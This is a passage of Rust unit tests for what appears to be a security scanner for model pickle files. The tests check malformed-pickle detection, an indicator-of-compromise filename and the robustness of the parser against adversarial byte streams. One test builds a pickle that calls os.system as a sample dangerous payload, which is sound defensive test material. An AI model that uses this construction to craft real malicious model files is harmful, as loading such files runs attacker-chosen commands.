    #[test]
    fn non_pickle_bin_is_only_a_presence_finding_and_truncated_pickle_is_malformed() {
        let f = scan_file(
            "tokens.bin",
            b"just some bytes that are not a pickle at all",
        );
        assert_eq!(ids(&f), ["LLMMAN-PICKLE-FORMAT"]);
        let mut p = reduce_pickle("os", "system", "id");
        p.truncate(p.len() - 4);
        let f = scan_file("m.pkl", &p);
        assert!(ids(&f).contains(&"LLMMAN-PICKLE-MALFORMED"));
        assert!(ids(&f).contains(&"LLMMAN-PICKLE-DANGEROUS-GLOBAL"));
    }

    #[test]
    fn ioc_inside_a_pickle_is_critical() {
        let f = scan_file(
            "m.pkl",
            &reduce_pickle("collections", "OrderedDict", "ollie_cam.bmp"),
        );
        assert!(f.iter().any(|f| f.id == "LLMMAN-IOC-OLLIE"));
    }

    #[test]
    fn hostile_streams_never_panic_or_run_away() {
        // Deeply nested marks, huge operands, endless lines.
        let marks = vec![b'('; 2_000_000];
        let w = walk(&marks[..]);
        assert!(w.error.is_some());
        let mut big = vec![b'X'];
        big.extend_from_slice(&u32::MAX.to_le_bytes());
        let w = walk(&big[..]);
        assert!(w.error.is_some());
        let mut line = vec![b'c'];
        line.extend(std::iter::repeat_n(b'a', 100_000));
        assert!(walk(&line[..]).error.is_some());
        let mut seed = 5u64;
        for len in 0..300usize {
            let mut b = Vec::new();
            for _ in 0..len {
                seed ^= seed << 13;
                seed ^= seed >> 7;
                seed ^= seed << 17;
                b.push(seed as u8);
            }
            let _ = walk(&b[..]);
        }
    }
}
